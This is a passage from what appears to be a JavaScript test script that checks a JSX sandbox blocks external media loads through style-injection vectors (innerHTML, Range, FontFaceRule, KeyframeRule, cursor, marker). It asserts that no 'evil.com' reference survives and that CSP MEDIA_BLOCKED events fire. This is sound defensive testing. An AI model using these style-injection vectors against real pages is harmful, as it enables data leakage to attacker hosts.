        assert.equal(String(v || '').includes('evil.com'), false, `[${engineName}] R6 入口 ${k} 不得残留外链域名: ${v}`);
      }
      const r6Blocked = r6.events.filter((e) => e.kind === 'csp' && e.code === 'MEDIA_BLOCKED').length;
      assert.ok(r6Blocked >= 10, `[${engineName}] R6 全部入口应命中 MEDIA_BLOCKED，实际 ${r6Blocked}`);
    }
    pass(`[${engineName}] <style> innerHTML/insertAdjacent*/innerText/跨片拼接/Range/FontFaceRule/KeyframeRule/cursor/marker 全拦截`);
  } finally {
    await browser.close();
  }
}

console.log(`\n✓ check-r303-jsx-sandbox: all ${passedChecks} checks passed!`);
